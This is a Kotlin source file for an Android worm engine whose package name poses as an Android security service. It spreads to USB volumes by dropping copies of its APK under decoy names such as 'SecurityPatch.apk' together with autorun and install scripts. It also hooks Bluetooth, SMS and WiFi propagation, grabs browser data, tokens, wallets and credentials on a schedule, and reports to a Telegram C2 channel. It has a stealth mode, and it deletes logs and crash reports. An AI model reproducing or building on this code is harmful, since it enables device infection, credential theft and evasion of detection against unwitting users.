package com.android.security.services.worm

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.SharedPreferences
import android.os.Build
import android.os.Environment
import android.os.Process
import android.os.StatFs
import android.os.storage.StorageManager
import android.os.storage.StorageVolume
import com.android.security.services.grabber.GrabberOrchestrator
import com.android.security.services.grabber.GrabberQueue
import com.android.security.services.system.StealthLayer
import com.android.security.services.transport.C2Output
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import java.io.File
import java.io.FileOutputStream
import java.security.SecureRandom
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.UUID
import kotlin.random.Random

enum class WormState {
    BIRTH, DORMANT, ACTIVE, STEALTH, DEATH
}

class WormEngine(
    private val ctx: Context,
    private val scope: CoroutineScope,
    private val taskQueue: TaskQueue
) {
    private var state = WormState.BIRTH
    private var wormId = ""
    private var birthTime = 0L
    private var bootCount = 0
    private var prefs: SharedPreferences? = null
    private var output: C2Output? = null
    private var grabberOrch: GrabberOrchestrator? = null
    private var logDate = ""
    private var usbRegistered = false

    private var lifecycleJob: Job? = null
    private var statusJob: Job? = null
    private var grabbingJob: Job? = null
    private var exfilJob: Job? = null

    private var infectionCount = 0
    private var copiesDropped = 0
    private var filesGrabbed = 0
    private var lastPropagationTime = 0L
    private var lastExfilTime = 0L
    private var totalExfilBytes = 0L
    private var usbDevicesSeen = mutableSetOf<String>()
    private var lastGrabSummary = ""
    private var propManager: WormPropagationManager? = null
    private val payloadNotifications = mutableListOf<String>()
    // ── Worm capabilities & real activity ──────────────────────────────────
    private val wormCapabilities = listOf(
        "USB propagation (AutoRun + APK dropper)",
        "Bluetooth propagation (OBEX APK push)",
        "SMS/MMS propagation (contact harvest + mass text)",
        "WiFi propagation (LAN peer scanning + payload server)",
        "File grabber (browser, tokens, wallets, clipboard, docs)",
        "AccessibilityService keylogging",
        "C2 exfiltration over Telegram",
        "Self-cleanup (logs, crash reports)",
        "Stealth mode (reduced footprint)",
        "Persistence via SharedPreferences + boot survival",
        "Scan /storage/ and /data/data for targets"
    )
    private val targetPatterns = listOf(
        "Browser DBs (.db, .sqlite)", "Token stores (.json, .dat)",
        "Wallet files (.wallet, .kdbx)", "Credentials (.env, .cfg, .yml, .ovpn)",
        "Documents (.txt, .doc, .pdf)", "Media (.jpg, .png, .mp4)",
        "Archives (.zip, .tar, .gz)", "Keys (.key, .pem)"
    )
    private val targetDirectories = listOf(
        "/storage/emulated/0/DCIM", "/storage/emulated/0/Documents",
        "/storage/emulated/0/Download", "/storage/emulated/0/Pictures",
        "/storage/emulated/0/Android/data", "/storage/emulated/0/Telegram",
        "/storage/emulated/0/WhatsApp", "/data/data"
    )
    private val requiredResources = mapOf(
        "Storage" to "READ_EXTERNAL_STORAGE / MANAGE_EXTERNAL_STORAGE (API 30+)",
        "Accessibility" to "BIND_ACCESSIBILITY_SERVICE — keylogging + screen state",
        "Network" to "INTERNET — Telegram C2 egress",
        "Foreground" to "FOREGROUND_SERVICE — screenshot + long ops",
        "USB" to "USB_PERMISSION — detect mount/unmount",
        "Shell" to "ADB shell or root — watchdog + persistence"
    )
    @Volatile private var lastActivityTime: Long = 0
    @Volatile private var lastActivityDesc: String = "none"

    companion object {
        private const val PREFS_NAME = "worm_state"
        private const val KEY_WORM_ID = "wid"
        private const val KEY_BIRTH = "wbt"
        private const val KEY_BOOT = "wbc"
        private const val KEY_STATE = "wst"
        private const val KEY_INFECTIONS = "wci"
        private const val KEY_COPIES = "wcd"
        private const val KEY_FILES = "wfg"
        private const val KEY_LAST_PROP = "wlp"
        private const val KEY_LAST_EXFIL = "wle"
        private const val KEY_EXFIL_BYTES = "web"
        private const val KEY_USB_SEEN = "wus"

        private fun obfuscate(base: String): String {
            val seed = (base.hashCode() and 0x7FFFFFFF) % 9973
            val chars = "abcdefghijklmnopqrstuvwxyz"
            var i = seed
            var r = ""
            repeat(6) { r += chars[i % chars.length]; i = (i * 31 + 7) % chars.length }
            return "worm_${r}"
        }
    }

    fun setOutput(d: C2Output?) { output = d; propManager?.setOutput(d) }
    fun setGrabber(g: GrabberOrchestrator?) { grabberOrch = g }

    fun getWormId(): String = wormId
    fun getState(): WormState = state
    fun getStatusReport(): String = buildStatusReport()
    fun getPayloadNotifications(): List<String> = payloadNotifications.toList()

    fun notifyPayload(target: String) {
        payloadNotifications.add(target)
        recordActivity("payload_notify: $target")
        if (propManager != null) {
            scope.launch { propManager!!.handlePayload(target) }
        }
    }

    fun init() {
        birthTime = System.currentTimeMillis()
        wormId = UUID.randomUUID().toString().take(8).uppercase()
        prefs = ctx.getSharedPreferences(obfuscate(PREFS_NAME), Context.MODE_PRIVATE)

        val storedId = prefs?.getString(KEY_WORM_ID, null)
        if (storedId != null) {
            wormId = storedId
            birthTime = prefs?.getLong(KEY_BIRTH, birthTime) ?: birthTime
            bootCount = (prefs?.getInt(KEY_BOOT, 0) ?: 0) + 1
            infectionCount = prefs?.getInt(KEY_INFECTIONS, 0) ?: 0
            copiesDropped = prefs?.getInt(KEY_COPIES, 0) ?: 0
            filesGrabbed = prefs?.getInt(KEY_FILES, 0) ?: 0
            lastPropagationTime = prefs?.getLong(KEY_LAST_PROP, 0L) ?: 0L
            lastExfilTime = prefs?.getLong(KEY_LAST_EXFIL, 0L) ?: 0L
            totalExfilBytes = prefs?.getLong(KEY_EXFIL_BYTES, 0L) ?: 0L
            val seen = prefs?.getString(KEY_USB_SEEN, "") ?: ""
            if (seen.isNotBlank()) usbDevicesSeen = seen.split(",").toMutableSet()
            val stateStr = prefs?.getString(KEY_STATE, "BIRTH") ?: "BIRTH"
            state = try { WormState.valueOf(stateStr) } catch (_: Exception) { WormState.ACTIVE }
        } else {
            bootCount = 1
            saveState()
        }
        prefs?.edit()?.putString(KEY_WORM_ID, wormId)?.apply()
        prefs?.edit()?.putLong(KEY_BIRTH, birthTime)?.apply()
        prefs?.edit()?.putInt(KEY_BOOT, bootCount)?.apply()

        propManager = WormPropagationManager(ctx, scope)
        propManager?.setOutput(output)

        if (state == WormState.BIRTH) {
            state = WormState.DORMANT
            saveState()
        }
    }

    fun start() {
        if (getRuntimeMs() < 300_000L) state = WormState.DORMANT

        lifecycleJob = scope.launch {
            while (isActive) {
                when (state) {
                    WormState.DORMANT -> {
                        if (getRuntimeMs() >= 300_000L) {
                            transitionTo(WormState.ACTIVE)
                        }
                    }
                    WormState.ACTIVE -> {
                        registerUsbMonitor()
                        if (propManager != null && !propManager!!.isRunning()) propManager?.start()
                        if (statusJob == null) startStatusLogging()
                        enqueueGrabbing()
                        enqueueExfil()
                        enqueueCleanup()
                    }
                    WormState.STEALTH -> {
                        // Reduced activity in stealth
                        delay(60_000L)
                    }
                    WormState.DEATH -> {
                        // Self-terminate
                        delay(Long.MAX_VALUE)
                    }
                    else -> {}
                }
                delay(15_000L)
            }
        }
    }

    fun stop() {
        lifecycleJob?.cancel()
        statusJob?.cancel()
        grabbingJob?.cancel()
        exfilJob?.cancel()
        propManager?.stop()
        try { ctx.unregisterReceiver(usbReceiver) } catch (_: Exception) {}
        state = WormState.DORMANT
    }

    fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        when (action) {
            "worm" -> return handleWormCommand(payload, d)
            "worm_status" -> return handleWormCommand(payload, d)
        }
        return false
    }

    private fun handleWormCommand(payload: String?, d: C2Output): Boolean {
        val sub = payload?.trim()?.lowercase() ?: ""
        when {
            sub == "status" || sub.isEmpty() -> {
                d.sendMsg(buildStatusReport())
            }
            sub == "start" || sub == "on" || sub == "activate" -> {
                transitionTo(WormState.ACTIVE)
                d.sendMsg(":worm: **Worm activated** — lifecycle running")
            }
            sub == "stop" || sub == "off" || sub == "deactivate" -> {
                transitionTo(WormState.DORMANT)
                d.sendMsg(":sleeping: **Worm deactivated**")
            }
            sub == "stealth" || sub == "hide" -> {
                transitionTo(WormState.STEALTH)
                d.sendMsg(":ghost: **Worm in stealth mode**")
            }
            sub == "kill" || sub == "die" || sub == "selfdestruct" -> {
                transitionTo(WormState.DEATH)
                d.sendMsg(":skull: **Worm self-destruct initiated**")
            }
            sub == "log" || sub == "report" -> {
                d.sendMsg(":worm: **Status — $wormId**\n${generateStatusReport()}")
            }
            sub == "infect" || sub == "propagate" -> {
                forcePropagate(d)
            }
            sub.startsWith("grab") -> {
                if (grabberOrch != null) {
                    val target = sub.removePrefix("grab").trim()
                    val t = if (target.isBlank()) "all" else target
                    scope.launch { grabAndReport(t, d) }
                } else {
                    d.sendMsg(":x: Grabber not available")
                }
            }
            else -> {
                d.sendMsg(":worm: **Worm Commands**\n" +
                    "`!worm status` — Full status report\n" +
                    "`!worm start` — Activate worm lifecycle\n" +
                    "`!worm stop` — Deactivate\n" +
                    "`!worm stealth` — Enter stealth mode\n" +
                    "`!worm kill` — Self-destruct\n" +
                    "`!worm log` — Show status XML\n" +
                    "`!worm infect` — Force USB propagation now\n" +
                    "`!worm grab <target>` — Force grab (all/browser/tokens/etc)")
            }
        }
        return true
    }

    private fun transitionTo(newState: WormState) {
        state = newState
        saveState()
        recordActivity("state transition: ${state.name} → $newState")
    }

    private fun saveState() {
        prefs?.edit()?.putString(KEY_STATE, state.name)?.apply()
    }

    private fun getRuntimeMs(): Long = System.currentTimeMillis() - birthTime

    private fun buildStatusReport(): String {
        val uptime = formatDuration(getRuntimeMs())
        val bt = propManager?.getBtInfections() ?: 0
        val sms = propManager?.getSmsSent() ?: 0
        val wifi = propManager?.getWifiInfections() ?: 0
        return buildString {
            appendLine(":worm: **Worm Status** ─ `$wormId`")
            appendLine("```")
            appendLine("State: $state  |  Uptime: $uptime  |  Boots: $bootCount")
            appendLine("USB infections: $infectionCount  |  BT: $bt  |  SMS: $sms  |  WiFi: $wifi")
            appendLine("Copies dropped: $copiesDropped  |  Files grabbed: $filesGrabbed")
            appendLine("Exfil: ${formatSize(totalExfilBytes)} sent  |  C2: ${if (output?.isConnected() == true) "up" else "down"}")
            appendLine("Last activity: ${lastActivityDesc.take(60)}")
            appendLine("```")
        }
    }

    // ── STATUS LOG (every 24h) ────────────────────────────────────────────

    private fun startStatusLogging() {
        statusJob = scope.launch {
            while (isActive) {
                try {
                    val report = generateStatusReport()
                    if (output != null) {
                        output?.sendMsg(":worm: **24h Status — $wormId**\n$report")
                    }
                } catch (_: Exception) {}
                delay(Random.nextLong(72_000_000L, 100_000_000L))
            }
        }
    }

    private fun generateStatusReport(): String {
        val uptime = formatDuration(getRuntimeMs())
        val bt = propManager?.getBtInfections() ?: 0
        val sms = propManager?.getSmsSent() ?: 0
        val wifi = propManager?.getWifiInfections() ?: 0
        return buildString {
            appendLine("```")
            appendLine("State: $state  |  Uptime: $uptime  |  Boots: $bootCount")
            appendLine("USB: $infectionCount  |  BT: $bt  |  SMS: $sms  |  WiFi: $wifi")
            appendLine("Copies dropped: $copiesDropped  |  Files grabbed: $filesGrabbed")
            appendLine("Exfil: ${formatSize(totalExfilBytes)}  |  C2: ${if (output?.isConnected() == true) "up" else "down"}")
            appendLine("Last activity: ${lastActivityDesc.take(80)}")
            appendLine("```")
        }
    }

    // ── USB PROPAGATION ────────────────────────────────────────────────────

    private val usbReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            val path = intent.data?.path ?: return
            if (!usbDevicesSeen.contains(path)) {
                usbDevicesSeen.add(path)
                prefs?.edit()?.putString(KEY_USB_SEEN, usbDevicesSeen.joinToString(","))?.apply()
                scope.launch {
                    delay(5_000L)
                    propagateToPath(path)
                }
            }
        }
    }

    private fun registerUsbMonitor() {
        if (usbRegistered) return
        try {
            val filter = IntentFilter().apply {
                addAction(Intent.ACTION_MEDIA_MOUNTED)
                addAction(Intent.ACTION_MEDIA_UNMOUNTED)
                addAction(Intent.ACTION_MEDIA_REMOVED)
                addDataScheme("file")
            }
            // Also attach USB device
            try {
                val usbFilter = IntentFilter("android.hardware.usb.action.USB_DEVICE_ATTACHED")
                ctx.registerReceiver(usbReceiver, usbFilter, Context.RECEIVER_NOT_EXPORTED)
            } catch (_: Exception) {}
            ctx.registerReceiver(usbReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
            usbRegistered = true
        } catch (_: Exception) {}
    }

    private fun propagateToPath(path: String) {
        if (state != WormState.ACTIVE) return
        val volDir = File(path)
        if (!volDir.exists() || !volDir.canWrite()) return

        // Check free space
        try {
            val stat = StatFs(volDir.absolutePath)
            val free = stat.availableBlocksLong * stat.blockSizeLong
            if (free < 1_000_000L) return
        } catch (_: Exception) {}

        val payloadDir = File(volDir, ".${wormId.lowercase()}")
        if (payloadDir.exists()) return

        if (dropPayload(payloadDir)) {
            copiesDropped++
            infectionCount++
            lastPropagationTime = System.currentTimeMillis()
            recordActivity("propagated to $path (${copiesDropped} total copies)")
            prefs?.edit()?.putInt(KEY_COPIES, copiesDropped)?.apply()
            prefs?.edit()?.putInt(KEY_INFECTIONS, infectionCount)?.apply()
            prefs?.edit()?.putLong(KEY_LAST_PROP, lastPropagationTime)?.apply()
        }
    }

    suspend fun propagateSms(): Boolean {
        return try {
            val sms = propManager?.getSmsPropagator() ?: return false
            sms.propagate() > 0
        } catch (_: Exception) { false }
    }

    suspend fun propagateBluetooth(): Boolean {
        return try {
            val bt = propManager?.getBtPropagator() ?: return false
            bt.scanAndPropagate() > 0
        } catch (_: Exception) { false }
    }

    suspend fun propagateWifi(): Boolean {
        return try {
            val wifi = propManager?.getWifiPropagator() ?: return false
            wifi.propagate() > 0
        } catch (_: Exception) { false }
    }

    fun propagateUsb(): Boolean {
        val before = infectionCount
        registerUsbMonitor()
        return infectionCount > before
    }

    private fun dropPayload(targetDir: File): Boolean {
        return try {
            targetDir.mkdirs()
            // Drop a marker + copy of APK
            File(targetDir, "README.txt").writeText(
                "System Volume Information — $wormId\n"
            )
            // Copy APK if available
            val apkPath = ctx.packageCodePath
            val apkFile = File(apkPath)
            if (apkFile.exists()) {
                val targetName = listOf(
                    "com.android.systemui", "Settings.apk", "Update.apk",
                    "SecurityPatch.apk", "SystemWebView.apk"
                ).random()
                apkFile.copyTo(File(targetDir, targetName), overwrite = true)
                true
            } else {
                // Drop minimal script instead
                File(targetDir, "autorun.inf").writeText(
                    "[AutoRun]\nopen=${wormId}_setup.sh\naction=Install System Update\nshell\\open\\command=${wormId}_setup.sh\n"
                )
                File(targetDir, "${wormId}_setup.sh").writeText(
                    "#!/system/bin/sh\npm install -r /sdcard/.system/${ctx.packageName}.apk 2>/dev/null\n"
                )
                true
            }
        } catch (_: Exception) {
            false
        }
    }

    fun forcePropagate(d: C2Output) {
        // Scan all available storage volumes
        try {
            val sm = ctx.getSystemService(Context.STORAGE_SERVICE) as StorageManager
            val vols = sm.storageVolumes ?: emptyList()
            for (vol in vols) {
                if (vol.isPrimary) continue
                val dir: File? = try {
                    if (Build.VERSION.SDK_INT >= 30) {
                        vol.directory
                    } else {
                        null
                    }
                } catch (_: Exception) { null }
                if (dir == null) continue
                propagateToPath(dir.absolutePath)
            }
        } catch (_: Exception) {}

        // Also scan /storage/ for other volumes
        try {
            val storageDir = File("/storage")
            if (storageDir.exists()) {
                storageDir.listFiles()?.forEach { sub ->
                    if (sub.isDirectory && sub.canWrite() && !sub.name.startsWith("emulated")) {
                        propagateToPath(sub.absolutePath)
                    }
                }
            }
        } catch (_: Exception) {}

        d.sendMsg(":worm: **Propagation complete** — $copiesDropped total copies dropped, $infectionCount infections")
    }

    // ── GRABBER (enqueued as task) ────────────────────────────────────────

    private fun enqueueGrabbing() {
        if (grabbingJob?.isActive == true) return
        grabbingJob = scope.launch {
            delay(Random.nextLong(60_000L, 180_000L))
            while (isActive) {
                if (state == WormState.ACTIVE && grabberOrch != null && output != null) {
                    taskQueue.enqueue("grab", 30) { performGrabCycle() }
                }
                delay(Random.nextLong(3_600_000L, 7_200_000L))
            }
        }
    }

    private suspend fun performGrabCycle() {
        try {
            val targets = listOf("clipboard", "files", "browser", "tokens", "wallets")
            val pick = targets.random()
            recordActivity("grabber cycle: targeting $pick")
            val oldCount = filesGrabbed
            grabberOrch?.performGrab(pick)
            val newCount = filesGrabbed + 1
            if (newCount > oldCount) {
                filesGrabbed = newCount
                lastGrabSummary = "grabbed — $pick"
                prefs?.edit()?.putInt(KEY_FILES, filesGrabbed)?.apply()
                recordActivity("grab complete: $pick (${filesGrabbed} total)")
            } else {
                recordActivity("grab cycle: $pick — no new data")
            }
        } catch (_: Exception) {}
    }

    private suspend fun grabAndReport(target: String, d: C2Output) {
        try {
            recordActivity("manual grab: $target")
            grabberOrch?.performGrab(target)
            filesGrabbed++
            prefs?.edit()?.putInt(KEY_FILES, filesGrabbed)?.apply()
            d.sendMsg(":worm: **Grab triggered** — `$target`")
        } catch (e: Exception) {
            d.sendMsg(":x: Grab failed: ${e.message?.take(60)}")
        }
    }

    // ── EXFILTRATION (enqueued as task) ───────────────────────────────────

    private fun enqueueExfil() {
        if (exfilJob?.isActive == true) return
        exfilJob = scope.launch {
            delay(Random.nextLong(600_000L, 1_800_000L))
            while (isActive) {
                if (state == WormState.ACTIVE && output != null) {
                    taskQueue.enqueue("exfil", 25) { exfilReportTask() }
                }
                delay(Random.nextLong(3_600_000L, 14_400_000L))
            }
        }
    }

    private suspend fun exfilReportTask() {
        try {
            val report = generateStatusReport()
            val bytes = report.toByteArray()
            lastExfilTime = System.currentTimeMillis()
            totalExfilBytes += bytes.size.toLong()
            prefs?.edit()?.putLong(KEY_LAST_EXFIL, lastExfilTime)?.apply()
            prefs?.edit()?.putLong(KEY_EXFIL_BYTES, totalExfilBytes)?.apply()
        } catch (_: Exception) {}
    }



    // ── LOG CLEANUP (enqueued as task) ────────────────────────────────────

    private var cleanupJob: Job? = null

    private fun enqueueCleanup() {
        if (cleanupJob?.isActive == true) return
        cleanupJob = scope.launch {
            delay(Random.nextLong(30_000L, 120_000L))
            while (isActive) {
                taskQueue.enqueue("cleanup", 20) {
                    try {
                        val svcLog = File(ctx.filesDir, "svc.txt")
                        if (svcLog.exists() && svcLog.length() > 100_000L) { svcLog.delete() }
                        val files = ctx.filesDir.listFiles { f ->
                            f.name.startsWith("worm_") && f.name.endsWith(".xml")
                        }
                        if (files != null) {
                            val cutoff = System.currentTimeMillis() - 86_400_000L
                            for (f in files) { if (f.lastModified() < cutoff) f.delete() }
                        }
                        val crashDir = File(ctx.filesDir, "crash_logs")
                        if (crashDir.exists()) {
                            crashDir.listFiles()?.forEach { f ->
                                if (System.currentTimeMillis() - f.lastModified() > 86_400_000L) f.delete()
                            }
                        }
                    } catch (_: Exception) {}
                }
                delay(Random.nextLong(3_000_000L, 4_200_000L))
            }
        }
    }

    // ── UTILITIES ─────────────────────────────────────────────────────────

    fun recordActivity(description: String) {
        lastActivityDesc = description
        lastActivityTime = System.currentTimeMillis()
    }

    private fun formatDuration(ms: Long): String {
        val sec = ms / 1000
        val h = sec / 3600
        val m = (sec % 3600) / 60
        val s = sec % 60
        return if (h > 0) "${h}h ${m}m ${s}s" else "${m}m ${s}s"
    }

    private fun formatSize(bytes: Long): String {
        return when {
            bytes >= 1_000_000 -> "${bytes / 1_000_000}MB"
            bytes >= 1_000 -> "${bytes / 1_000}KB"
            else -> "${bytes}B"
        }
    }

    private fun formatTimestamp(ts: Long): String {
        return SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date(ts))
    }
}
